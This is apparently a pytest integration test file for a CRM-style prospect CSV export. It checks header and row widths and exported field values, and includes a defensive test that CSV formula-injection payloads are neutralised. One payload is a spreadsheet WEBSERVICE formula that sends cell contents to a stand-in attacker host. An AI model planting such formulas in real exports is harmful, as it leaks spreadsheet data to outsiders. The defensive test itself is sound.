"""CSV export contract.

A header that disagrees with its rows is worse than a missing column: every
field after the mismatch is silently mislabelled, and the file still opens
cleanly. Observed live after a column was added to the row builder but not to
the header.
"""

from __future__ import annotations

import csv
import io

import pytest
from sqlalchemy import select

from app.api.system import EXPORT_COLUMNS, _csv_safe
from app.models.base import BuyerTier, OrgStatus, ProspectStatus
from app.models.organization import Organization
from app.models.person import Person
from app.models.prospect import Prospect

pytestmark = pytest.mark.integration


@pytest.fixture
def exported(db):
    organization = Organization(
        canonical_name="Northwind Analytics",
        normalized_name="northwind analytics",
        name_block_key="nort-anal-2",
        country_code="GB", primary_domain="northwind-analytics.com",
        status=OrgStatus.ACTIVE, icp_score=80.0,
    )
    db.add(organization)
    db.flush()

    person = Person(
        organization_id=organization.id, full_name="Ada Okonkwo",
        normalized_name="ada okonkwo", first_name="ada", last_name="okonkwo",
        title_raw="Co-Founder & CEO", title_normalized="co-founder & ceo",
        buyer_tier=BuyerTier.TIER_1, confidence=0.9,
        booking_url="https://cal.com/ada",
    )
    db.add(person)
    db.flush()

    db.add(
        Prospect(
            person_id=person.id, organization_id=organization.id,
            status=ProspectStatus.ACCEPTED, confidence=0.8,
            full_name=person.full_name, title=person.title_raw,
            buyer_tier=BuyerTier.TIER_1, company_name=organization.canonical_name,
            domain=organization.primary_domain, country_code="GB",
            booking_url=person.booking_url, icp_score=80.0,
        )
    )
    db.commit()

    # Through the real HTTP stack: the export is a streaming response, and
    # exercising the route rather than the function also covers auth and the
    # content-disposition contract the UI's download button relies on.
    from fastapi.testclient import TestClient

    from app.config import get_settings
    from app.db import get_db
    from app.main import create_app

    app = create_app()
    app.dependency_overrides[get_db] = lambda: db

    token = get_settings().api_token
    headers = {"Authorization": f"Bearer {token}"} if token else {}

    with TestClient(app) as client:
        response = client.get(
            "/api/export/prospects.csv",
            params={"status": "accepted", "limit": 10},
            headers=headers,
        )
    assert response.status_code == 200, response.text
    assert "text/csv" in response.headers["content-type"]
    return list(csv.reader(io.StringIO(response.text)))


def test_every_row_matches_the_header_width(exported):
    header = exported[0]
    assert header == EXPORT_COLUMNS
    for index, row in enumerate(exported[1:], start=1):
        assert len(row) == len(header), (
            f"row {index} has {len(row)} fields against {len(header)} columns — "
            "every field after the mismatch is mislabelled"
        )


def test_the_prospect_is_the_row(exported):
    header, row = exported[0], exported[1]
    record = dict(zip(header, row))
    assert record["full_name"] == "Ada Okonkwo"
    assert record["company"] == "Northwind Analytics"
    assert record["buyer_tier"] == "tier_1"


def test_a_booking_link_is_exported_as_a_contact(exported):
    record = dict(zip(exported[0], exported[1]))
    assert record["booking_url"] == "https://cal.com/ada"


def test_the_evidence_url_points_back_at_provenance(exported):
    record = dict(zip(exported[0], exported[1]))
    assert record["evidence_url"].startswith("/api/prospects/")


@pytest.mark.parametrize(
    "payload",
    ['=WEBSERVICE("https://attacker.example/?"&A2)', "+1+1", "@SUM(A1)", "-1"],
)
def test_formula_payloads_stay_neutralised(payload):
    assert _csv_safe(payload).startswith("'")
